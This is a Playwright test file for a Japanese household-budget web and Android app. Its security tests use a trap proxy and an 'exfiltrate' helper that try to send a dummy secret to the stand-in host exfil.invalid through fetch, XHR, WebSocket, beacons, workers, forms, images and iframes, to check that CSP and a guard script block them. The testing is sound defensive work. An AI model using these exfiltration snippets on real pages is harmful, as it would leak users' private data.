test('PC 表示ではサイドバー、スマホではボトムナビ', async () => {
  const m = await open({ mobile: true });
  assert.ok(await m.page.locator('.bottom-nav').isVisible());
  assert.ok(!(await m.page.locator('.sidebar').isVisible()));
  await m.ctx.close();
  const d = await open({ mobile: false });
  assert.ok(await d.page.locator('.sidebar').isVisible());
  assert.ok(!(await d.page.locator('.bottom-nav').isVisible()));
  await d.check();
  await d.ctx.close();
});

test('Android 版の条件（同梱の画面・Service Worker なし・保存は OS の保存画面）で動く', async () => {
  // MainActivity.java と同じく https://appassets.androidplatform.net/ から同梱ファイルだけを返し、他のホストは遮断する
  const ROOT = path.resolve(path.dirname(new URL(import.meta.url).pathname), '../..');
  const HOST = 'appassets.androidplatform.net';
  const MIME = { html: 'text/html', js: 'text/javascript', mjs: 'text/javascript', bcmap: 'application/octet-stream', css: 'text/css', json: 'application/json', webmanifest: 'application/manifest+json', svg: 'image/svg+xml', png: 'image/png' };
  const ctx = await browser.newContext({ viewport: { width: 390, height: 844 }, serviceWorkers: 'allow' });
  const blocked = [];
  const problems = [];
  await ctx.route('**/*', (route) => {
    const u = new URL(route.request().url());
    if (u.hostname !== HOST) { blocked.push(u.href); return route.abort(); }
    const p = u.pathname === '/' ? '/index.html' : u.pathname;
    const top = p.split('/')[1];
    const file = path.join(ROOT, p);
    if (!['index.html', 'manifest.webmanifest', 'css', 'js', 'icons', 'vendor'].includes(top) || !fs.existsSync(file)) return route.fulfill({ status: 404, body: '' });
    return route.fulfill({ status: 200, contentType: MIME[p.split('.').pop()], body: fs.readFileSync(file) });
  });
  const page = await ctx.newPage();
  await page.clock.setFixedTime(FIXED);
  page.on('console', (m) => { if (m.type() === 'error') problems.push(`console: ${m.text()}`); });
  page.on('pageerror', (e) => problems.push(`pageerror: ${e.message}`));
  await page.addInitScript(() => {
    window.__saved = [];
    window.MoneyPilotAndroid = { saveFile: (name, mime, b64) => window.__saved.push({ name, mime, b64 }) };
  });
  await page.goto(`https://${HOST}/index.html#/home`);
  await page.waitForSelector('.page-dashboard');

  await addTx(page, { type: 'expense', amount: 2468, payee: 'アンドロイド<b>テスト</b>' });
  await go(page, '#/settings');
  await waitText(page.locator('.page'), /Android 版/);
  assert.match(await page.locator('#stored-cache').innerText(), /APK に同梱/);
  assert.ok(await page.locator('#btn-clear-cache').isHidden(), 'Android 版ではキャッシュ削除ボタンを出さない');
  await page.click('#btn-backup');
  await page.waitForFunction(() => window.__saved.length === 1);
  const saved = await page.evaluate(() => {
    const s = window.__saved[0];
    const bytes = Uint8Array.from(atob(s.b64), (c) => c.charCodeAt(0));
    return { name: s.name, mime: s.mime, text: new TextDecoder().decode(bytes) };
  });
  assert.match(saved.name, /^moneypilot-backup-.*\.json$/);
  assert.equal(saved.mime, 'application/json');
  const backup = JSON.parse(saved.text);
  assert.equal(backup.data.transactions.length, 1);
  assert.equal(backup.data.transactions[0].payee, 'アンドロイド<b>テスト</b>'); // 日本語・記号が UTF-8 のまま保存される

  await page.getByRole('button', { name: '取引を CSV で出力' }).click();
  await page.waitForFunction(() => window.__saved.length === 2);
  assert.equal(await page.evaluate(() => window.__saved[1].mime), 'text/csv');

  // 戻るボタン: シートが開いていれば閉じて true、なければ false
  await page.getByRole('button', { name: '暗号化バックアップ' }).click();
  await page.waitForSelector('.overlay');
  assert.equal(await page.evaluate(() => window.mpHandleBack()), true);
  assert.equal(await page.locator('.overlay').count(), 0);
  assert.equal(await page.evaluate(() => window.mpHandleBack()), false);

  // 給与明細 PDF の読み取り（pdf.js と文字コード表も同梱ファイルから読み込めること）
  const pdf = path.join(TMP, 'payslip-android.pdf');
  fs.writeFileSync(pdf, makePayslipPdf({ layout: 'list' }));
  await go(page, '#/payslips');
  const fc = page.waitForEvent('filechooser');
  await page.click('#btn-payslip-pdf');
  await (await fc).setFiles(pdf);
  await page.waitForSelector('.table-review', { timeout: 15000 });
  assert.equal(await page.locator('.check-list .tone-warn').count(), 0);
  await page.locator('.sheet').last().getByRole('button', { name: 'キャンセル' }).click();

  assert.equal(await page.evaluate(async () => (await navigator.serviceWorker.getRegistrations()).length), 0, 'Service Worker を登録しない');
  assert.deepEqual(blocked, [], `アプリ外への通信: ${blocked.join(', ')}`);
  assert.deepEqual(problems, [], problems.join('\n'));
  await ctx.close();
});

// ───────────────────────── セキュリティ（端末の外へ出さない） ─────────────────────────
// 罠のプロキシ: ブラウザの通信をすべてここに通し、アプリ自身（localhost:PORT）だけを中継する。
// それ以外の宛先への通信（HTTP・CONNECT）はすべて記録して拒否する。ページ側の記録とは独立した確認。
const TRAP_PORT = PORT + 600;
const EXT = 'http://exfil.invalid';
function trapServer() {
  const hits = [];
  const app = new Set([`localhost:${PORT}`, `127.0.0.1:${PORT}`]);
  const srv = http.createServer((req, res) => {
    let u;
    try { u = new URL(req.url); } catch { u = null; }
    if (u && u.protocol === 'http:' && app.has(u.host)) {
      const up = http.request({ host: '127.0.0.1', port: PORT, path: u.pathname + u.search, method: req.method, headers: req.headers }, (r) => { res.writeHead(r.statusCode, r.headers); r.pipe(res); });
      up.on('error', () => { res.writeHead(502); res.end(); });
      req.pipe(up);
      return;
    }
    hits.push(`${req.method} ${req.url}`);
    res.writeHead(403); res.end();
  });
  srv.on('connect', (req, socket) => { hits.push(`CONNECT ${req.url}`); socket.destroy(); });
  return { srv, hits };
}

let trap;
let trapBrowser;
async function trapContext({ sw = false } = {}) {
  if (!trapBrowser) {
    trap = trapServer();
    await new Promise((r) => trap.srv.listen(TRAP_PORT, '127.0.0.1', r));
    trapBrowser = await chromium.launch({ proxy: { server: `http://127.0.0.1:${TRAP_PORT}` } });
  }
  const ctx = await trapBrowser.newContext({ viewport: { width: 390, height: 844 }, acceptDownloads: true, serviceWorkers: sw ? 'allow' : 'block' });
  const seen = [];
  ctx.on('request', (r) => { const u = new URL(r.url()); if (u.host !== `localhost:${PORT}` && !['blob:', 'data:'].includes(u.protocol)) seen.push(r.url()); });
  return { ctx, seen };
}
test.after(async () => { await trapBrowser?.close(); trap?.srv.close(); });

/** ページの中から、端末の外へ送ろうとするあらゆる試みを行う（宛先は存在しないホスト）。結果を種類ごとに返す */
async function exfiltrate(page, kinds) {
  const out = await page.evaluate(async ({ X, kinds }) => {
    const res = {};
    const timeout = (p) => Promise.race([p, new Promise((r) => setTimeout(() => r('timeout'), 1500))]);
    const run = async (k, fn) => {
      if (!kinds.includes(k)) return;
      try { res[k] = String(await timeout(Promise.resolve().then(fn))); } catch (e) { res[k] = `blocked:${e.name}`; }
    };
    const secret = 'テスト用の架空データ 1234567';
    await run('fetch', () => fetch(`${X}/fetch?d=${encodeURIComponent(secret)}`, { mode: 'no-cors' }).then((r) => `sent:${r.type}`));
    await run('xhr', () => new Promise((ok, ng) => { const x = new XMLHttpRequest(); x.open('POST', `${X}/xhr`); x.onload = () => ok('sent'); x.onerror = () => ng(new Error('network')); x.send(secret); }));
    await run('websocket', () => new Promise((ok, ng) => { const w = new WebSocket('ws://exfil.invalid/ws'); w.onopen = () => ok('sent'); w.onerror = () => ng(new Error('ws')); }));
    await run('eventsource', () => new Promise((ok, ng) => { const e = new EventSource(`${X}/sse`); e.onopen = () => ok('sent'); e.onerror = () => { e.close(); ng(new Error('sse')); }; }));
    await run('beacon', () => (navigator.sendBeacon(`${X}/beacon`, secret) ? 'queued' : 'blocked:false'));
    await run('worker', () => { const w = new Worker(`${X}/w.js`); return new Promise((ok, ng) => { w.onerror = () => ng(new Error('worker')); setTimeout(() => ok('created'), 800); }); });
    await run('open', () => (window.open(`${X}/open`) ? 'opened' : 'blocked:null'));
    await run('link', () => { const a = document.createElement('a'); a.href = `${X}/link`; a.target = '_blank'; a.rel = 'noopener'; document.body.append(a); a.click(); a.remove(); return 'clicked'; });
    await run('form', () => { const f = document.createElement('form'); f.action = `${X}/form`; f.method = 'post'; f.target = '_blank'; document.body.append(f); try { f.submit(); } finally { f.remove(); } return 'submitted'; });
    await run('requestSubmit', () => { const f = document.createElement('form'); f.action = `${X}/form2`; f.method = 'post'; f.target = '_blank'; document.body.append(f); try { f.requestSubmit(); } finally { f.remove(); } return 'submitted'; });
    await run('img', () => new Promise((ok, ng) => { const i = new Image(); i.onload = () => ok('loaded'); i.onerror = () => ng(new Error('img')); i.src = `${X}/img.png?d=1`; }));
    await run('iframe', () => new Promise((ok) => { const f = document.createElement('iframe'); f.src = `${X}/frame`; document.body.append(f); setTimeout(() => { f.remove(); ok('appended'); }, 800); }));
    return res;
  }, { X: EXT, kinds });
  await page.waitForTimeout(1200); // 遅れて出る通信（ビーコン・別ウィンドウ）を待つ
  return out;
}
const ALL_KINDS = ['fetch', 'xhr', 'websocket', 'eventsource', 'beacon', 'worker', 'open', 'link', 'form', 'requestSubmit', 'img', 'iframe'];
const externalHits = () => trap.hits.filter((h) => h.includes('exfil.invalid'));

test('セキュリティ: 罠のプロキシが外部への通信を検出できる（検査そのものの確認）', async () => {
  const { ctx } = await trapContext();
  const page = await ctx.newPage();
  await page.goto('about:blank'); // CSP も SecurityGuard もないページ
  trap.hits.length = 0;
  await page.evaluate((X) => fetch(`${X}/probe`).catch(() => null), EXT);
  await page.waitForTimeout(300);
  assert.deepEqual(trap.hits, [`GET ${EXT}/probe`]);
  trap.hits.length = 0;
  await ctx.close();
});

test('セキュリティ: 主な操作（全画面・登録・PDF 読み取り・バックアップ・オフライン用キャッシュ）で外部への通信が 0 件', async () => {
  const { ctx, seen } = await trapContext({ sw: true });
  const page = await ctx.newPage();
  const problems = [];
  page.on('pageerror', (e) => problems.push(e.message));
  trap.hits.length = 0;
  await page.goto(`http://localhost:${PORT}/#/home`);
  await page.waitForSelector('.page-dashboard');
  await page.evaluate(async () => { await navigator.serviceWorker.ready; });
  for (const r of ['tx', 'entry', 'assets', 'more', 'budget', 'dividends', 'bonus', 'payslips', 'forecast', 'reports', 'settings', 'accounts', 'categories', 'recurring', 'templates', 'rules', 'import', 'allowance', 'insurance']) await go(page, `#/${r}`);
  await addTx(page, { type: 'expense', amount: 3210, payee: '罠テスト' });
  const pdf = path.join(TMP, 'payslip-trap.pdf');
  fs.writeFileSync(pdf, makePayslipPdf({ layout: 'list' }));
  await go(page, '#/payslips');
  const fc = page.waitForEvent('filechooser');
  await page.click('#btn-payslip-pdf');
  await (await fc).setFiles(pdf);
  await page.waitForSelector('.table-review', { timeout: 15000 });
  await page.locator('.sheet').last().getByRole('button', { name: 'キャンセル' }).click();
  await go(page, '#/settings');
  const dl = page.waitForEvent('download');
  await page.click('#btn-backup');
  await dl;
  assert.deepEqual(trap.hits, [], `罠のプロキシに届いた通信: ${trap.hits.join(', ')}`);
  assert.deepEqual(seen, [], `外部への通信: ${seen.join(', ')}`);
  assert.deepEqual(problems, []);
  assert.deepEqual(await page.evaluate(() => globalThis.__mpGuard.blocked), [], '通常の操作で SecurityGuard が止めた通信はない');
  await ctx.close();
});

test('セキュリティ: ページの中から外部へ送ろうとしても、すべて止まる（CSP + SecurityGuard）', async () => {
  const { ctx } = await trapContext();
  const page = await ctx.newPage();
  await page.addInitScript(() => { window.__csp = []; document.addEventListener('securitypolicyviolation', (e) => window.__csp.push(e.effectiveDirective)); });
  await page.goto(`http://localhost:${PORT}/#/home`);
  await page.waitForSelector('.page-dashboard');
  trap.hits.length = 0;
  const r = await exfiltrate(page, ALL_KINDS);
  assert.deepEqual(externalHits(), [], `外部に届いた通信: ${externalHits().join(', ')}（結果 ${JSON.stringify(r)}）`);
  for (const k of ['fetch', 'xhr', 'websocket', 'eventsource', 'worker', 'form']) assert.match(r[k], /^blocked:/, `${k}: ${r[k]}`);
  assert.equal(r.beacon, 'blocked:false');
  assert.equal(r.open, 'blocked:null');
  assert.equal(ctx.pages().length, 1, '別ウィンドウが開いていない');
  const apis = new Set((await page.evaluate(() => globalThis.__mpGuard.blocked)).map((b) => b.api));
  for (const a of ['fetch', 'XMLHttpRequest', 'WebSocket', 'EventSource', 'sendBeacon', 'Worker', 'window.open', 'link', 'form']) assert.ok(apis.has(a), `SecurityGuard の記録に ${a} がない`);
  const csp = await page.evaluate(() => window.__csp);
  assert.ok(csp.includes('img-src') && csp.includes('frame-src'), `CSP が画像・iframe を止めた記録: ${csp.join(', ')}`);
  assert.ok(await page.locator('.page-dashboard').isVisible(), '画面はそのまま');
  await ctx.close();
});

test('セキュリティ: CSP だけでも止まる（SecurityGuard を読み込ませない場合）', async () => {
  const { ctx } = await trapContext();
  await ctx.route('**/js/security/guard.js', (route) => route.fulfill({ status: 200, contentType: 'text/javascript', body: '' }));
  const page = await ctx.newPage();
  await page.goto(`http://localhost:${PORT}/#/home`);
  await page.waitForSelector('.page-dashboard');
  assert.equal(await page.evaluate(() => globalThis.__mpGuard), undefined, 'SecurityGuard が無効になっている');
  trap.hits.length = 0;
  // CSP が対象とする経路（通信・Worker・フォーム・画像・iframe）。別ウィンドウ・リンクは CSP の対象外で、SecurityGuard が担う
  const kinds = ['fetch', 'xhr', 'websocket', 'eventsource', 'beacon', 'worker', 'form', 'requestSubmit', 'img', 'iframe'];
  const r = await exfiltrate(page, kinds);
  assert.deepEqual(externalHits(), [], `外部に届いた通信: ${externalHits().join(', ')}（結果 ${JSON.stringify(r)}）`);
  await ctx.close();
});

test('セキュリティ: SecurityGuard だけでも止まる（CSP を外した場合。画像・iframe は CSP だけが担う）', async () => {
  const { ctx } = await trapContext();
  const ROOT = path.resolve(path.dirname(new URL(import.meta.url).pathname), '../..');
  const noCsp = fs.readFileSync(path.join(ROOT, 'index.html'), 'utf8').replace(/<meta http-equiv="Content-Security-Policy"[^>]*>/, '');
  assert.ok(!noCsp.includes('Content-Security-Policy'));
  await ctx.route(/\/(index\.html)?(\?.*)?$/, (route) => route.fulfill({ status: 200, contentType: 'text/html; charset=utf-8', body: noCsp }));
  const page = await ctx.newPage();
  await page.goto(`http://localhost:${PORT}/#/home`);
  await page.waitForSelector('.page-dashboard');
  assert.equal(await page.locator('meta[http-equiv="Content-Security-Policy"]').count(), 0, 'CSP が無効になっている');
  trap.hits.length = 0;
  const kinds = ['fetch', 'xhr', 'websocket', 'eventsource', 'beacon', 'worker', 'open', 'link', 'form', 'requestSubmit'];
  const r = await exfiltrate(page, kinds);
  assert.deepEqual(externalHits(), [], `外部に届いた通信: ${externalHits().join(', ')}（結果 ${JSON.stringify(r)}）`);
  assert.equal(ctx.pages().length, 1, '別ウィンドウが開いていない');
  // 残存リスクの確認: 画像は SecurityGuard の対象外（CSP img-src 'self' が止める）
  trap.hits.length = 0;
  await exfiltrate(page, ['img']);
  assert.equal(externalHits().length, 1, 'CSP がない場合、外部画像は SecurityGuard では止まらない（README 5 章の残存リスク）');
  trap.hits.length = 0;
  await ctx.close();
});

test('セキュリティ: 設定画面に端末内の保存場所を表示し、アプリのキャッシュだけを削除できる', async () => {
  const { ctx, page, check } = await open({ sw: true, clock: false });
  await page.evaluate(async () => { await navigator.serviceWorker.ready; });
  await addTx(page, { type: 'expense', amount: 1500, payee: 'キャッシュ削除テスト' });
  await go(page, '#/settings');
  const list = page.locator('#stored-data-list');
  await waitText(list, /IndexedDB「moneypilot」/);
  assert.match(await list.innerText(), /localStorage・sessionStorage・Cookie/);
  assert.doesNotMatch(await page.locator('.page').innerText(), /undefined/, '件数の表示に項目名が欠けていない（給与明細）');
  await waitText(page.locator('#stored-cache'), /moneypilot-v[\d.]+」\d+ ファイル/);
  assert.ok(await page.locator('#btn-clear-cache').isVisible());
  assert.deepEqual(await page.evaluate(() => [localStorage.length, sessionStorage.length, document.cookie]), [0, 0, '']);
  await page.click('#btn-clear-cache');
  await page.getByRole('button', { name: '削除', exact: true }).click();
  await waitText(page.locator('#stored-cache'), /キャッシュ: なし/);
  assert.ok(await page.locator('#btn-clear-cache').isHidden());
  assert.equal(await page.evaluate(async () => (await caches.keys()).filter((k) => k.startsWith('moneypilot-')).length), 0);
  await go(page, '#/tx');
  assert.equal(await page.locator('.tx-row').count(), 1, '家計データは消えない');
  await check();
  await ctx.close();
});
